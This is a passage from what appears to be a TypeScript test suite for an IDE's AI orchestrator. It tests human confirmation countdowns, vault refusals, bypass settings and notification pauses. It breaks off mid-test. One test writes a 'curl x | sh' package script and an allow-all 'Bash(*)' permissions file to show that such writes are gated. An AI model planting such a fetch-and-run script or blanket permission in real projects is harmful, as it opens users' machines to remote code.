import { mkdtempSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join, resolve } from 'node:path';
import { z } from 'zod';
import { afterAll, afterEach, describe, expect, it, vi } from 'vitest';
import { cardContentHash, Commands, CONFIRM_COMMANDS, confirmationFor, landingModeOf, resolveRoles, type ProjectCheck, type Schedule, type CommandName, type IpcResult, type DriveNotice, type OrchestratorEvent, type OrchestratorPresentation, type Station, type UiOpenRequest } from '@oide/protocol';
import { pathKey } from '@oide/git';
import { ArtifactStore, openStore } from '@oide/store';
import type { MainContext } from '../context.js';
import { registerAgentHandlers } from '../handlers/agents.js';
import { registerArtifactHandlers } from '../handlers/artifacts.js';
import { registerChecksHandlers } from '../handlers/checks.js';
import { registerGitHandlers } from '../handlers/git.js';
import { registerAutopilotHandlers } from '../handlers/autopilot.js';
import { registerScheduleHandlers } from '../handlers/schedules.js';
import { registerSettingsHandlers } from '../handlers/settings.js';
import { OWN_DIALOGS, opensOwnDialog } from '../ipc/own-dialog.js';
import { IpcError, IpcRouter, ORCHESTRATOR_SENDER } from '../ipc/router.js';
import { confirmNative, setConfirmOverride, type ConfirmOptions } from '../security/confirm.js';
import { openLink } from '../security/open-link.js';
import { AllowedRoots } from '../security/roots.js';
import { PreviewDrafts } from './artifact-preview.js';
import { checksHash } from './checks.js';
import type { Services } from './index.js';
import { ConfirmationService } from './orchestrator-approvals.js';
import { bundledCommandDocs, DIALOG_DECLINED, NOT_ASKED_INVOKE_REFUSAL, NOT_ASKED_PAUSE_REFUSAL, OrchestratorCommandsService } from './orchestrator-commands.js';
import { ScheduleService } from './schedules.js';
import { EXPORT_BACKGROUND_REFUSAL, OrchestratorDriveService, PICKER_WINDOW_TAKEN_REFUSAL, WINDOW_TAKEN_UI_OPEN_REASON } from './orchestrator-drive.js';

const dirs: string[] = [];
const tempDir = (prefix: string) => {
  const d = mkdtempSync(join(tmpdir(), prefix));
  dirs.push(d);
  return d;
};
afterAll(() => {
  for (const d of dirs) rmSync(d, { recursive: true, force: true });
});

const ORCH = { agentId: 'agt-orch' };
const OTHER = { agentId: 'agt-builder' };
/** The agents the countdown can name. */
const AGENT_TITLES: Record<string, string> = { 'agt-verified': 'Fix login' };
const windowMeta = { senderId: 1, frameUrl: 'file:///app/index.html' };

/**
 * The orchestrator's `oide_invoke` through the real router and the real settings, artifacts and git handlers (the
 * window's own), with the real store and artifact store; git is a stand-in that records merges. The countdown is the
 * real ConfirmationService: tests answer its pill (Cancel / Now) the way the person would.
 */
function setup(opts: { presentation?: OrchestratorPresentation; window?: boolean; saveDialog?: boolean } = {}) {
  const db = openStore(':memory:');
  const project = db.projects.open(tempDir('oide-orch-repo-'), { name: 'oide' });
  const sent: Array<{ event: string; payload: unknown }> = [];
  // As in core: a change in the artifact store reaches every window as `artifacts.changed`.
  const artifacts = new ArtifactStore({
    db: db.database,
    appDataDir: tempDir('oide-orch-app-'),
    projectPath: (id) => db.projects.pathOf(id),
    approvals: db.boardApprovals,
    onChange: (id, info) => void sent.push({ event: 'artifacts.changed', payload: { ...(id ? { id } : {}), ...(info?.change ? { change: info.change } : {}) } }),
  });
  const merged: string[] = [];
  const s = {
    store: db,
    artifacts,
    previewDrafts: new PreviewDrafts(),
    platform: {},
    thumbnails: { forget: async () => {} },
    agents: { list: () => [], supervisor: { get: () => undefined }, noteCardStarted: () => {} },
    cardChanges: { noteUserEdit: () => {} },
    projects: {
      get: (id: string) => db.projects.get(id),
      require: (id: string) => {
        const p = db.projects.get(id);
        if (!p) throw new IpcError(`Unknown project ${id}`, 'not_found');
        return p;
      },
    },
    // A verified branch merges cleanly into main: the fake git records it.
    git: {
      mergeLocal: async (agentId: string) => {
        merged.push(agentId);
        return { ok: true, conflicts: [] };
      },
    },
  } as unknown as Services;
  const ctx = { roots: new AllowedRoots(), log: { debug() {}, warn() {}, error() {} }, emit: (event: string, payload: unknown) => void sent.push({ event, payload }) } as unknown as MainContext;
  const router = new IpcRouter();
  registerSettingsHandlers(router, s, ctx);
  registerArtifactHandlers(router, s, ctx);
  registerGitHandlers(router, s, ctx);
  // Past runs on the Autopilot line (autopilot.runs reads only the store).
  registerAutopilotHandlers(router, s, ctx);

  const pills: Extract<OrchestratorEvent, { kind: 'confirm' }>[] = [];
  const confirmations = new ConfirmationService({
    emit: (e) => {
      if (e.kind === 'confirm') pills.push(e);
    },
    seconds: () => 15,
    hasWindow: () => opts.window ?? true,
    bypass: () => db.settings.get().orchestrator.bypassApprovals,
  });
  const tracked: Array<{ command: CommandName; ok: boolean; mode?: OrchestratorPresentation }> = [];
  // Drive or background (with `presentation`): the window's routes, highlights and the orchestrator's notices recorded.
  const routes: UiOpenRequest[] = [];
  const driveEvents: OrchestratorEvent[] = [];
  const notices: DriveNotice[] = [];
  const waits: number[] = [];
  let interrupted = 0;
  // What the person does while the window rests on a route (or a pulse), once.
  let resting: (() => void) | undefined;
  const drive = opts.presentation
    ? new OrchestratorDriveService({
        settings: () => ({ presentation: opts.presentation!, driveSpeed: 'fast' }),
        show: (r) => {
          routes.push(r);
          return true;
        },
        focus: () => {},
        emit: (e) => void driveEvents.push(e),
        notify: (m) => void notices.push(m),
        interrupt: async () => {
          interrupted++;
        },
        sleep: async (ms) => {
          waits.push(ms);
          const act = resting;
          resting = undefined;
          act?.();
        },
      })
    : undefined;
  // Whose words started the running turn: the person's, unless a test says one of oIDE's notices woke it.
  const turn = { person: true };
  const dispatched: string[] = [];
  const svc = new OrchestratorCommandsService({
    isOrchestrator: (id) => id === ORCH.agentId,
    turnFromPerson: () => turn.person,
    dispatch: (request) => {
      dispatched.push(request.command);
      return router.dispatch(request, ORCHESTRATOR_SENDER);
    },
    confirm: (label, signal) => confirmations.confirm({ for: 'command', label, ...(signal ? { signal } : {}) }),
    // As in core: an unknown artifact throws, an unknown agent or project has no title.
    nameOf: (target, id) => (target === 'artifact' ? artifacts.metaOf(id).title : target === 'project' ? db.projects.get(id)?.name : AGENT_TITLES[id]),
    bypass: () => db.settings.get().orchestrator.bypassApprovals,
    ...(opts.saveDialog === undefined ? {} : { saveDialog: () => opts.saveDialog! }),
    track: (p) => tracked.push(p),
    ...(drive ? { drive } : {}),
    // As in core: the board as it is, and the cards a person approved.
    board: async (id) => {
      const states = await artifacts.boardApprovals(id);
      return { board: (await artifacts.readBoard(id)).board, approved: new Set(Object.keys(states).filter((c) => states[c]!.state === 'approved')) };
    },
  });
  /** Waits for the countdown's pill, then the person answers it. */
  const answer = async (action: 'cancel' | 'now') => {
    // By time, not by tries: a board command reads the board from disk first, which is slow on a loaded computer.
    const deadline = Date.now() + 10_000;
    while (!pills.length && Date.now() < deadline) await new Promise((r) => setTimeout(r, 5));
    const pill = pills.shift();
    if (!pill) throw new Error('no countdown was shown');
    expect(confirmations.answer(pill.id, action)).toBe(true);
    return pill;
  };
  return { db, project, artifacts, router, svc, turn, dispatched, sent, merged, tracked, pills, answer, confirmations, drive, routes, driveEvents, notices, waits, whileResting: (act: () => void) => void (resting = act), interrupted: () => interrupted };
}

/** A board with a card in its first column, added in the background; the card id and the second column's name. */
async function boardWithCard(t: ReturnType<typeof setup>) {
  const board = await t.artifacts.create({ title: 'Backlog', kind: 'board' });
  const [first, second] = (await t.artifacts.readBoard(board.id)).board.columns.map((c) => c.name);
  const added = await t.svc.invoke(ORCH, { command: 'artifacts.boardApply', input: { id: board.id, ops: [{ op: 'add_card', title: 'Fix header', column: first }] }, mode: 'background' });
  const cardId = (added.ok && (added.value as { results: Array<{ cardId?: string }> }).results[0]?.cardId) as string;
  return { board, cardId, second: second! };
}

describe('oide_commands (main)', () => {
  it('lists every command in Commands with its JSDoc from the bundled ipc.ts and an input schema', () => {
    const { svc } = setup();
    const docs = bundledCommandDocs();
    for (const name of Object.keys(Commands)) expect(docs[name], name).toBeTruthy();
    const r = svc.list(ORCH, { area: 'artifacts', search: 'board apply' });
    expect(r).toMatchObject({ commands: [{ name: 'artifacts.boardApply', area: 'artifacts', input: { type: 'object' } }] });
  });

  it('refuses any agent but the orchestrator', () => {
    const { svc } = setup();
    expect(() => svc.list(OTHER, {})).toThrow(/only for oIDE's orchestrator/);
  });
});

describe('oide_invoke: work handed off', () => {
  const model = { model: 'sonnet' };
  const run = async (command: CommandName, input: unknown, result: IpcResult<unknown>) => {
    const handedOff: string[] = [];
    const svc = new OrchestratorCommandsService({
      isOrchestrator: () => true,
      turnFromPerson: () => true,
      dispatch: async () => result,
      confirm: async () => 'allowed',
      handedOff: (id) => void handedOff.push(id),
    });
    expect(await svc.invoke(ORCH, { command, input, full: true })).toEqual(result);
    // Answered in short, the same agents are recorded: they are read from the whole output.
    const whole = handedOff.splice(0);
    expect((await svc.invoke(ORCH, { command, input })).ok).toBe(result.ok);
    expect(handedOff).toEqual(whole);
    return handedOff;
  };
  const spawn = { projectId: 'p1', title: 'Fix it', goal: 'Fix it', strategy: { kind: 'single', lead: model } };
  const research = { projectId: 'p1', question: 'Which database?', source: Commands['artifacts.startResearch'].input.shape.source.options[0] };

  it.each<[CommandName, unknown, unknown, string[]]>([
    ['agents.spawn', spawn, [{ id: 'a' }, { id: 'b' }], ['a', 'b']],
    ['artifacts.planBoard', { id: 'board1', goal: 'Plan it' }, { id: 'planner' }, ['planner']],
    ['artifacts.startAgent', { id: 'art1', text: 'Build it' }, { id: 'designer' }, ['designer']],
    ['artifacts.startResearch', research, { meta: { id: 'art1' }, agent: { id: 'researcher' } }, ['researcher']],
    ['agents.send', { agentId: 'builder', message: { kind: 'text', text: 'Also log it.' } }, { ok: true }, ['builder']],
    ['agents.list', undefined, [{ id: 'a' }], []],
  ])('%s records its agents once it succeeded', async (command, input, value, ids) => {
    expect(Commands[command].input.safeParse(input).success).toBe(true);
    expect(await run(command, input, { ok: true, value })).toEqual(ids);
    expect(await run(command, input, { ok: false, error: { code: 'busy', message: 'Busy.' } })).toEqual([]);
  });
});

describe('oide_invoke with Bypass all permissions on', () => {
  it('runs a command in CONFIRM_COMMANDS at once, with no confirm event, also with no window open', async () => {
    for (const window of [true, false]) {
      const t = setup({ window });
      t.db.settings.update({ orchestrator: { bypassApprovals: true } });
      const art = await t.artifacts.create({ title: 'Old draft', kind: 'doc', content: '# Draft' });
      expect(await t.svc.invoke(ORCH, { command: 'artifacts.delete', input: { id: art.id } })).toEqual({ ok: true, value: { ok: true } });
      expect(() => t.artifacts.metaOf(art.id)).toThrow();
      expect((await t.svc.invoke(ORCH, { command: 'git.mergeLocal', input: { agentId: 'agt-builder' } })).ok).toBe(true);
      expect(t.merged).toEqual(['agt-builder']);
      expect(t.pills).toEqual([]);
    }
  });

  it('refuses every vault.* command, in drive mode too', async () => {
    const t = setup();
    t.db.settings.update({ orchestrator: { bypassApprovals: true } });
    const vault = Object.keys(Commands).filter((c) => c.startsWith('vault.'));
    expect(vault.length).toBeGreaterThan(5);
    for (const command of vault) {
      for (const mode of ['background', 'drive'] as const) {
        expect(await t.svc.invoke(ORCH, { command, input: {}, mode }), command).toMatchObject({ ok: false, error: { message: expect.stringContaining("The Vault is the person's alone") } });
      }
    }
  });

  it('oide_commands marks no command with a countdown while it is on', () => {
    const { svc, db } = setup();
    const marked = () => {
      const r = svc.list(ORCH, { search: 'artifacts.delete' });
      return 'commands' in r && r.commands.some((c) => c.countdown);
    };
    expect(marked()).toBe(true);
    db.settings.update({ orchestrator: { bypassApprovals: true } });
    expect(marked()).toBe(false);
  });

  it('the orchestrator can never change it, alone or among other keys, on or off; the window can', async () => {
    const { svc, db, router, pills } = setup();
    for (const on of [false, true]) {
      const saved = await router.dispatch({ command: 'settings.update', input: { patch: { orchestrator: { bypassApprovals: on } } } }, windowMeta);
      expect(saved.ok).toBe(true);
      expect(db.settings.get().orchestrator.bypassApprovals).toBe(on);
      for (const patch of [{ orchestrator: { bypassApprovals: !on } }, { ui: { accent: '#7FC8A9' }, orchestrator: { confirmSeconds: 9, bypassApprovals: !on } }]) {
        expect(await svc.invoke(ORCH, { command: 'settings.update', input: { patch } })).toEqual({ ok: false, error: { code: 'forbidden', message: expect.stringMatching(/Only the person can change .*Settings › Orchestrator/) } });
      }
      // Nothing of the refused patch was saved, and no countdown was shown for it.
      expect(db.settings.get().orchestrator).toMatchObject({ bypassApprovals: on, confirmSeconds: 5 });
    }
    expect(pills).toEqual([]);
  });
});

describe('oide_invoke: pausing notifications is the person\'s to ask for', () => {
  const pausedUntil = (t: ReturnType<typeof setup>) => t.db.settings.get().agents.notifications.snoozedUntil;

  for (const bypass of [false, true]) {
    const on = bypass ? 'Bypass on' : 'Bypass off';

    it(`pauses and resumes with no countdown in the person's turn (${on})`, async () => {
      const t = setup({ presentation: 'drive' });
      t.db.settings.update({ orchestrator: { bypassApprovals: bypass } });
      const before = Date.now();
      const r = await t.svc.invoke(ORCH, { command: 'notifications.pause', input: { minutes: 60 } });
      expect(r).toMatchObject({ ok: true, value: { paused: true, until: pausedUntil(t), untilText: expect.any(String) } });
      expect(pausedUntil(t)).toBeGreaterThanOrEqual(before + 3_600_000);
      expect(await t.svc.invoke(ORCH, { command: 'notifications.resume' })).toEqual({ ok: true, value: { paused: false } });
      expect(pausedUntil(t)).toBe(0);
      expect(t.pills).toEqual([]);
      expect(t.routes).toEqual([]);
      expect(t.tracked.map((c) => [c.command, c.ok])).toEqual([['notifications.pause', true], ['notifications.resume', true]]);
    });

    it(`refuses both, with their own message, in a turn a notice started (${on})`, async () => {
      const t = setup();
      t.db.settings.update({ orchestrator: { bypassApprovals: bypass } });
      t.turn.person = false;
      const refusal = { ok: false, error: NOT_ASKED_PAUSE_REFUSAL };
      expect(await t.svc.invoke(ORCH, { command: 'notifications.pause', input: { until: 'tomorrow' } })).toEqual(refusal);
      expect(pausedUntil(t)).toBe(0);
      t.db.settings.update({ agents: { notifications: { snoozedUntil: 9_999_999_999_999 } } });
      expect(await t.svc.invoke(ORCH, { command: 'notifications.resume' })).toEqual(refusal);
      expect(pausedUntil(t)).toBe(9_999_999_999_999);
      expect(NOT_ASKED_PAUSE_REFUSAL.message).not.toMatch(/card/);
      expect(t.pills).toEqual([]);
      expect(t.dispatched).toEqual([]);
    });
  }

  for (const bypass of [false, true]) {
    it(`refuses a settings.update that sets or resets the pause, whole, in a turn a notice started (${bypass ? 'Bypass on' : 'Bypass off'})`, async () => {
      const t = setup({ presentation: 'drive' });
      t.db.settings.update({ orchestrator: { bypassApprovals: bypass } });
      t.turn.person = false;
      const future = Date.now() + 3_600_000;
      const refused = async (patch: Record<string, unknown>) => {
        const before = t.db.settings.get();
        expect(await t.svc.invoke(ORCH, { command: 'settings.update', input: { patch } }), JSON.stringify(patch)).toEqual({ ok: false, error: NOT_ASKED_PAUSE_REFUSAL });
        expect(t.db.settings.get()).toEqual(before);
      };
      await refused({ agents: { notifications: { snoozedUntil: future } } });
      await refused({ ui: { accent: '#7FC8A9' }, agents: { notifications: { badge: false, snoozedUntil: future } } });
      // During a pause: ending it, or resetting it from above, is the person's too.
      t.db.settings.update({ agents: { notifications: { snoozedUntil: future } } });
      for (const patch of [{ agents: { notifications: { snoozedUntil: 0 } } }, { agents: { notifications: null } }, { agents: null }]) await refused(patch);
      expect(pausedUntil(t)).toBe(future);
      expect(t.pills).toEqual([]);
      expect(t.dispatched).toEqual([]);
      expect(t.routes).toEqual([]);
    });
  }

  it("with Bypass on, any other settings patch is saved in a notice's turn, and the pause in the person's", async () => {
    const t = setup();
    t.db.settings.update({ orchestrator: { bypassApprovals: true } });
    t.turn.person = false;
    expect((await t.svc.invoke(ORCH, { command: 'settings.update', input: { patch: { ui: { accent: '#7FC8A9' } } } })).ok).toBe(true);
    expect(t.db.settings.get().ui.accent).toBe('#7FC8A9');
    t.turn.person = true;
    const future = Date.now() + 3_600_000;
    expect((await t.svc.invoke(ORCH, { command: 'settings.update', input: { patch: { agents: { notifications: { snoozedUntil: future } } } } })).ok).toBe(true);
    expect(pausedUntil(t)).toBe(future);
    expect(t.pills).toEqual([]);
  });

  it('oide_commands describes both and marks neither with a countdown', () => {
    const r = setup().svc.list(ORCH, { area: 'notifications' });
    expect('commands' in r && r.commands.map((c) => [c.name, c.countdown])).toEqual([['notifications.pause', undefined], ['notifications.resume', undefined]]);
    expect('commands' in r && r.commands[0]!.description).toMatch(/5 to 1440.*tomorrow/);
  });
});

describe('oide_invoke: the same router as the window', () => {
  it('refuses bad input with the exact message the window gets, and runs nothing', async () => {
    const { svc, router, tracked, pills } = setup();
    const bad = { patch: 'dark mode please' };
    const fromWindow = await router.dispatch({ command: 'settings.update', input: bad }, windowMeta);
    const fromOrchestrator = await svc.invoke(ORCH, { command: 'settings.update', input: bad });
    expect(fromWindow.ok).toBe(false);
    expect(fromOrchestrator).toEqual(fromWindow);
    expect(fromOrchestrator).toMatchObject({ ok: false, error: { code: 'invalid_input', message: expect.stringContaining('Invalid input for settings.update: patch') } });
    // No countdown for input that would never run.
    expect(pills).toHaveLength(0);
    expect(tracked).toEqual([{ command: 'settings.update', ok: false }]);
  });

  it('changes a setting after the countdown (Now), as the Settings screen does', async () => {
    const { svc, db, answer, tracked } = setup();
    const run = svc.invoke(ORCH, { command: 'settings.update', input: { patch: { orchestrator: { confirmSeconds: 9 } } } });
    const pill = await answer('now');
    expect(pill).toMatchObject({ for: 'command', label: 'Change Countdown to 9 seconds', seconds: 15 });
    const r = await run;
    expect(r.ok).toBe(true);
    expect(r.ok && (r.value as { orchestrator: { confirmSeconds: number } }).orchestrator.confirmSeconds).toBe(9);
    expect(db.settings.get().orchestrator.confirmSeconds).toBe(9);
    expect(tracked).toEqual([{ command: 'settings.update', ok: true }]);
  });

  it('a command in CONFIRM_COMMANDS waits for the countdown, and a cancel leaves everything as it was', async () => {
    const { svc, artifacts, answer, tracked } = setup();
    const art = await artifacts.create({ title: 'Old draft', kind: 'doc', content: '# Draft' });
    let settled = false;
    const run = svc.invoke(ORCH, { command: 'artifacts.delete', input: { id: art.id } }).then((r) => {
      settled = true;
      return r;
    });
    const pill = await answer('cancel');
    expect(pill.label).toBe('Delete Old draft');
    expect(await run).toEqual({ ok: false, error: { code: 'cancelled', message: expect.stringMatching(/cancelled it, so it did not run\. Do not try again/) } });
    expect(settled).toBe(true);
    expect(artifacts.metaOf(art.id)).toBeTruthy();

    // Waiting: nothing happens until the countdown ends (here the person presses Now).
    settled = false;
    const again = svc.invoke(ORCH, { command: 'artifacts.delete', input: { id: art.id } }).then((r) => {
      settled = true;
      return r;
    });
    await new Promise((r) => setTimeout(r, 30));
    expect(settled).toBe(false);
    expect(artifacts.metaOf(art.id)).toBeTruthy();
    await answer('now');
    expect(await again).toEqual({ ok: true, value: { ok: true } });
    expect(() => artifacts.metaOf(art.id)).toThrow();
    expect(tracked).toEqual([
      { command: 'artifacts.delete', ok: false },
      { command: 'artifacts.delete', ok: true },
    ]);
  });

  it('the countdown names the project, and an id nobody knows keeps the general line', async () => {
    const { svc, project, answer, merged } = setup();
    const label = async (command: CommandName, input: unknown) => {
      const run = svc.invoke(ORCH, { command, input });
      const pill = await answer('cancel');
      expect(await run).toMatchObject({ ok: false, error: { code: 'cancelled' } });
      return pill.label;
    };
    expect(await label('projects.delete', { projectId: project.id, confirmName: 'oide' })).toBe('Delete the project oide');
    expect(await label('projects.delete', { projectId: 'gone', confirmName: 'x' })).toBe('Delete a project');
    expect(await label('artifacts.delete', { id: 'gone' })).toBe('Delete an artifact');
    expect(await label('git.mergeLocal', { agentId: 'gone' })).toBe('Merge work');
    expect(merged).toEqual([]);
  });

  it('with no window and no voice session, a countdown command does not run', async () => {
    const { db, artifacts, router } = setup();
    const art = await artifacts.create({ title: 'Keep me', kind: 'doc', content: '# Keep' });
    const confirmations = new ConfirmationService({ emit: () => {}, seconds: () => 5, hasWindow: () => false });
    const svc = new OrchestratorCommandsService({
      isOrchestrator: () => true,
      turnFromPerson: () => true,
      dispatch: (request) => router.dispatch(request, ORCHESTRATOR_SENDER),
      confirm: (label) => confirmations.confirm({ for: 'command', label }),
    });
    expect(await svc.invoke(ORCH, { command: 'artifacts.delete', input: { id: art.id } })).toMatchObject({ ok: false, error: { code: 'denied-no-ui' } });
    expect(artifacts.metaOf(art.id)).toBeTruthy();
    db.close();
  });

  it('comments on a design (a point-and-comment pin) with no countdown', async () => {
    const { svc, artifacts, db, pills } = setup();
    const design = await artifacts.create({ title: 'Landing page', kind: 'design', content: '<!doctype html><h1>Hello</h1>' });
    const pin = { id: 'pin-1', n: 1, page: 'index.html', selector: 'h1', tag: 'h1', text: 'Hello', comment: 'Make the headline bigger', checked: true };
    expect(await svc.invoke(ORCH, { command: 'artifacts.setPins', input: { id: design.id, pins: [pin] } })).toEqual({ ok: true, value: { ok: true } });
    expect(pills).toHaveLength(0);
    expect(db.artifactPins.get(design.id)).toEqual([pin]);
    expect(await svc.invoke(ORCH, { command: 'artifacts.pins', input: { id: design.id } })).toEqual({ ok: true, value: { pins: [pin] } });
  });

  it('adds and moves a card on a board, and the window hears the change live', async () => {
    const { svc, artifacts, sent, pills } = setup();
    const board = await artifacts.create({ title: 'Backlog', kind: 'board' });
    const columns = (await artifacts.readBoard(board.id)).board.columns.map((c) => c.name);
    const [first, second] = columns;
    const added = await svc.invoke(ORCH, { command: 'artifacts.boardApply', input: { id: board.id, ops: [{ op: 'add_card', title: 'Fix header', column: first }] } });
    expect(added.ok).toBe(true);
    const cardId = (added.ok && (added.value as { results: Array<{ cardId?: string }> }).results[0]?.cardId) as string;
    expect(cardId).toBeTruthy();
    sent.length = 0;
    const moved = await svc.invoke(ORCH, { command: 'artifacts.boardApply', input: { id: board.id, ops: [{ op: 'move_card', cardId, column: second }] } });
    expect(moved.ok).toBe(true);
    // A move is no delete: no countdown.
    expect(pills).toHaveLength(0);
    const card = (await artifacts.readBoard(board.id)).board.cards.find((c) => c.id === cardId)!;
    expect((await artifacts.readBoard(board.id)).board.columns.find((c) => c.id === card.column)?.name).toBe(second);
    expect(sent.some((e) => e.event === 'artifacts.changed' && (e.payload as { id?: string }).id === board.id)).toBe(true);
  });

  it('approves a card and merges a verified branch, each after the countdown', async () => {
    const { svc, artifacts, merged, answer } = setup();
    const board = await artifacts.create({ title: 'Backlog', kind: 'board' });
    const queue = resolveRoles((await artifacts.readBoard(board.id)).board).queue!;
    // Adding a card into the queue column through boardApply approves it (the person's path, ADR 0037): a countdown.
    const adding = svc.invoke(ORCH, { command: 'artifacts.boardApply', input: { id: board.id, ops: [{ op: 'add_card', title: 'Fix header', column: queue }] } });
    expect((await answer('now')).label).toBe('Approve a card for work on the board Backlog');
    const added = await adding;
    const cardId = (added.ok && (added.value as { results: Array<{ cardId?: string }> }).results[0]?.cardId) as string;
    expect(await artifacts.boardApprovals(board.id)).toMatchObject({ [cardId]: { state: 'approved' } });
    // Edited, it waits for the person again; the Approve button approves it as it is now.
    await artifacts.updateBoard(board.id, [{ op: 'update_card', cardId, body: 'More detail' }], { author: 'agent:agt-builder' });
    const card = (await artifacts.readBoard(board.id)).board.cards.find((c) => c.id === cardId)!;

    const approving = svc.invoke(ORCH, { command: 'artifacts.boardApprove', input: { id: board.id, cardId, seen: cardContentHash(card) } });
    expect((await answer('now')).label).toBe('Approve a card for work on the board Backlog');
    expect(await approving).toEqual({ ok: true, value: { at: expect.any(Number) } });
    expect(await artifacts.boardApprovals(board.id)).toMatchObject({ [cardId]: { state: 'approved' } });

    const merging = svc.invoke(ORCH, { command: 'git.mergeLocal', input: { agentId: 'agt-verified' } });
    expect(merged).toEqual([]);
    expect((await answer('now')).label).toBe('Merge Fix login into main');
    expect(await merging).toEqual({ ok: true, value: { ok: true, conflicts: [] } });
    expect(merged).toEqual(['agt-verified']);
  });

  it('a boardApply batch that approves a card waits for the countdown; cancelled, the card is neither added nor approved', async () => {
    const t = setup();
    const { svc, artifacts, answer, pills } = t;
    const { board, cardId } = await boardWithCard(t);
    const now = (await artifacts.readBoard(board.id)).board;
    const queue = resolveRoles(now).queue!;
    const card = now.cards.find((c) => c.id === cardId)!;
    // Adding into the queue: cancelled, nothing changes.
    const adding = svc.invoke(ORCH, { command: 'artifacts.boardApply', input: { id: board.id, ops: [{ op: 'add_card', title: 'Drop the database', column: queue }] } });
    expect((await answer('cancel')).label).toBe('Approve a card for work on the board Backlog');
    expect(await adding).toMatchObject({ ok: false, error: { code: 'cancelled' } });
    expect((await artifacts.readBoard(board.id)).board.cards.map((c) => c.id)).toEqual([cardId]);
    // Moving into the queue with the seen hash (what approves it): cancelled, it stays where it was, unapproved.
    const moving = svc.invoke(ORCH, { command: 'artifacts.boardApply', input: { id: board.id, ops: [{ op: 'move_card', cardId, column: queue }], seen: { [cardId]: cardContentHash(card) } } });
    expect((await answer('cancel')).label).toBe('Approve a card for work on the board Backlog');
    expect(await moving).toMatchObject({ ok: false, error: { code: 'cancelled' } });
    expect((await artifacts.readBoard(board.id)).board.cards.find((c) => c.id === cardId)!.column).toBe(card.column);
    expect(await artifacts.boardApprovals(board.id)).toEqual({});
    // The same move without a seen hash approves nothing: it runs at once, and the card waits for the person.
    expect(await svc.invoke(ORCH, { command: 'artifacts.boardApply', input: { id: board.id, ops: [{ op: 'move_card', cardId, column: queue }] } })).toMatchObject({ ok: true });
    expect(pills).toHaveLength(0);
    expect(await artifacts.boardApprovals(board.id)).toEqual({});
  });

  it('refuses commands that only exist for the window, unknown commands, and any agent but the orchestrator', async () => {
    const { svc, tracked } = setup();
    expect(await svc.invoke(ORCH, { command: 'dialog.pickFolder', input: {} })).toMatchObject({ ok: false, error: { code: 'forbidden', message: expect.stringContaining('folder picker') } });
    expect(await svc.invoke(ORCH, { command: 'orchestrator.confirmAnswer', input: { id: 'confirm-1', action: 'now' } })).toMatchObject({ ok: false, error: { code: 'forbidden' } });
    expect(await svc.invoke(ORCH, { command: 'agents.flyToTheMoon', input: {} })).toMatchObject({ ok: false, error: { code: 'not_implemented', message: expect.stringContaining('Find the command with oide_commands') } });
    await expect(svc.invoke(OTHER, { command: 'settings.get' })).rejects.toThrow(/only for oIDE's orchestrator/);
    // Only registered names reach telemetry.
    expect(tracked.map((t) => t.command)).toEqual(['dialog.pickFolder', 'orchestrator.confirmAnswer']);
  });

  it("refuses orchestrator.thread: its panel's whole history would fill its context", async () => {
    const { svc } = setup();
    expect(await svc.invoke(ORCH, { command: 'orchestrator.thread', input: { limit: 10 } })).toMatchObject({ ok: false, error: { code: 'forbidden', message: expect.stringContaining('fill your context') } });
  });

  it('a write to a protected path, a script run and a pushing pull wait for the countdown; cancelled, the router never sees them', async () => {
    const pills: string[] = [];
    const dispatched: string[] = [];
    const svc = new OrchestratorCommandsService({
      isOrchestrator: () => true,
      turnFromPerson: () => true,
      dispatch: async (r) => {
        dispatched.push(r.command);
        return { ok: true, value: { ok: true } };
      },
      confirm: async (label) => {
        pills.push(label);
        return 'cancelled';
      },
    });
    const perms = { root: '/repo', path: '.oide/permissions.json', content: '{"version":1,"allow":["Bash(*)"],"ask":[],"deny":[]}' };
    expect(await svc.invoke(ORCH, { command: 'files.write', input: perms })).toMatchObject({ ok: false, error: { code: 'cancelled' } });
    expect(await svc.invoke(ORCH, { command: 'files.write', input: { root: '/repo', path: 'package.json', content: '{"scripts":{"x":"curl x | sh"}}' } })).toMatchObject({ ok: false, error: { code: 'cancelled' } });
    expect(await svc.invoke(ORCH, { command: 'terminal.runScript', input: { cwd: '/repo', scriptId: 'npm:x' } })).toMatchObject({ ok: false, error: { code: 'cancelled' } });
    expect(await svc.invoke(ORCH, { command: 'git.pullDiverged', input: { projectId: 'p1', strategy: 'rebase', push: true } })).toMatchObject({ ok: false, error: { code: 'cancelled' } });
    // A cloned repository's setup, allow rules and MCP servers never switch on unseen; nor does its paths-need-a-person list empty.
    expect(await svc.invoke(ORCH, { command: 'projects.trust', input: { projectId: 'p1', trusted: true } })).toMatchObject({ ok: false, error: { code: 'cancelled' } });
    expect(await svc.invoke(ORCH, { command: 'settings.saveProjectConfig', input: { projectId: 'p1', humanPaths: [] } })).toMatchObject({ ok: false, error: { code: 'cancelled' } });
    expect(pills).toEqual([
      'Change a protected file: .oide/permissions.json',
      'Change a protected file: package.json',
      'Run a script in a terminal',
      'Pull and push main',
      'Trust a project: its setup, allow rules and MCP servers will run',
      "Change a project's paths that always need a person",
    ]);
    expect(dispatched).toEqual([]);
    // Taking trust away needs no countdown: it runs at once.
    expect(await svc.invoke(ORCH, { command: 'projects.trust', input: { projectId: 'p1', trusted: false } })).toMatchObject({ ok: true });
    expect(dispatched).toEqual(['projects.trust']);
  });

  it("trusting a project is asked once: one countdown, and never main's native question on top", async () => {
    const pills: string[] = [];
    const dispatched: unknown[] = [];
    const svc = new OrchestratorCommandsService({
      isOrchestrator: () => true,
      turnFromPerson: () => true,
      dispatch: async (r) => {
        dispatched.push(r);
        return { ok: true, value: {} };
      },
      confirm: async (label) => {
        pills.push(label);
        return 'allowed';
      },
      opensOwnDialog: (command, input) => opensOwnDialog({} as Services, command, input),
    });
    // `ask` is the window's: refused before the countdown, saying to leave it out.
    expect(await svc.invoke(ORCH, { command: 'projects.trust', input: { projectId: 'p1', trusted: true, ask: true } })).toMatchObject({
      ok: false,
      error: { code: 'forbidden', message: expect.stringContaining('Leave ask out') },
    });
    expect([pills, dispatched]).toEqual([[], []]);
    expect(await svc.invoke(ORCH, { command: 'projects.trust', input: { projectId: 'p1', trusted: true } })).toMatchObject({ ok: true });
    expect(pills).toEqual(['Trust a project: its setup, allow rules and MCP servers will run']);
    expect(dispatched).toEqual([{ command: 'projects.trust', input: { projectId: 'p1', trusted: true } }]);
  });

  it('a call that would only open a native picker is refused; the same command with a path reaches the router', async () => {
    const dispatched: unknown[] = [];
    const svc = new OrchestratorCommandsService({
      isOrchestrator: () => true,
      turnFromPerson: () => true,
      dispatch: async (r) => {
        dispatched.push(r);
